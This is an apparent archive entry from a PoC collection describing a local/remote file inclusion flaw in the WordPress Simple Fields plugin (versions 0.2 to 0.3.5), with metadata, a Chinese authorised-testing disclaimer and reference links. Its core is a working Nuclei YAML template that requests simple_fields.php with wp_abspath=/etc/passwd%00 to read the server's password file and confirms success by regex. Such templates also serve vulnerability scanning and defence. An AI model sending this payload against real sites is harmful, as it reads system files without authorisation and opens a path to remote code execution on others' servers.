---
title: 'wp-simple-fields-lfi: WordPress Simple Fields 0.2 - 0.3.5 LFI/RFI/RCE'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Simple Fields
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-simple-fields-lfi.yaml
biupoc_url: https://poc.biu.life/ti/AXsTnWbjPMS1gFSqT9640SAxQtLhxkv7Tgz5_JM00E48UW0SuTP8VHOf2W8j2MQDaGh1xbxnulnkg_6cLm4boKSKeeFNtQ3NLprHAsYL5U7lt-E
references:
- https://www.exploit-db.com/exploits/44425
- https://www.grobinson.me/i-discovered-a-vulnerability-in-a-wordpress-plugin/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-simple-fields-local-file-inclusion-0-3-5
- https://www.levelblue.com/security-resources/software-updates/web-application-security-modsecurity-commercial-rules-update-for-april-2018/
- https://gist.github.com/0x240x23elu/2673bdb6a42cba6d3978478fc6b9ee70
---

# wp-simple-fields-lfi: WordPress Simple Fields 0.2 - 0.3.5 LFI/RFI/RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AXsTnWbjPMS1gFSqT9640SAxQtLhxkv7Tgz5_JM00E48UW0SuTP8VHOf2W8j2MQDaGh1xbxnulnkg_6cLm4boKSKeeFNtQ3NLprHAsYL5U7lt-E) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Simple Fields
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Simple Fields 0.2 is vulnerable to local file inclusion, remote file inclusion, and remote code execution.

## PoC

```yaml
id: wp-simple-fields-lfi

info:
  name: WordPress Simple Fields 0.2 - 0.3.5 LFI/RFI/RCE
  author: 0x240x23elu
  severity: high
  description: WordPress Simple Fields 0.2 is vulnerable to local file inclusion, remote file inclusion, and remote code execution.
  reference:
    - https://packetstormsecurity.com/files/147102/WordPress-Simple-Fields-0.3.5-File-Inclusion-Remote-Code-Execution.html
  metadata:
    max-request: 1
  tags: wp-plugin,lfi,packetstorm,wordpress,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/simple-fields/simple_fields.php?wp_abspath=/etc/passwd%00"

    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
        part: body
# digest: 4a0a0047304502210096e92f1e68930856b99f08a39db92f77f1c65c42cf19c54a403a80836b2dedd0022006ea242f37f2faaae2e27387d2f11ded0c66cf376f059e1152589fcf4d68bcab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-simple-fields-lfi-wordpress-simple-fields-0-2-0-3-5-lfi-rfi-rce.yaml`](../../pocs/2025/2025_wp-simple-fields-lfi-wordpress-simple-fields-0-2-0-3-5-lfi-rfi-rce.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-simple-fields-lfi.yaml
- https://www.exploit-db.com/exploits/44425
- https://www.grobinson.me/i-discovered-a-vulnerability-in-a-wordpress-plugin/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-simple-fields-local-file-inclusion-0-3-5
- https://www.levelblue.com/security-resources/software-updates/web-application-security-modsecurity-commercial-rules-update-for-april-2018/
- https://gist.github.com/0x240x23elu/2673bdb6a42cba6d3978478fc6b9ee70
